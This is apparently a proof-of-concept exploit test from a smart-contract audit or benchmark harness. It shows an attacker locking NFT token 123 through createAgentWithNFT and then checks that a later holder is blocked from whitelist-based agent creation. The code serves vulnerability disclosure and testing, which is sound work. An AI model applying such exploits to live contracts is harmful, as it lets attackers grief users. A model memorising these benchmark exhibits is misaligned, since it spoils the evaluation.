// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address alice = address(0xA11CE);
        address bob = address(0xB0B);
        address carol = address(0xCA201);

        _victim(bob);
        _attacker(alice);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(carol);
        blueprint.addWhitelistAddress(bob);

        nft.mint(carol, 124);
        nft.mint(alice, 123);

        bytes32 projectId1 = keccak256("project1");
        bytes32 projectId2 = keccak256("project2");
        bytes32 projectId3 = keccak256("project3");

        bytes memory dataBefore = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            projectId2, "proposal", address(0), "url", 124
        );
        vm.prank(carol);
        bool okBefore = _probe("whitelistCreate", address(blueprint), dataBefore);

        // Attack: Alice uses tokenId 123, locking it
        vm.prank(alice);
        blueprint.createAgentWithNFT(projectId1, "proposal", address(0), "url", 123);

        // Simulate transfer of NFT 123 to Bob
        nft.mint(bob, 123);

        bytes memory dataAfter = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            projectId3, "proposal", address(0), "url", 123
        );
        vm.prank(bob);
        bool okAfter = _probe("whitelistCreate", address(blueprint), dataAfter);

        assertTrue(okBefore, "before probe failed");
        assertFalse(okAfter, "after probe succeeded - whitelist bypasses lock");
    }
}
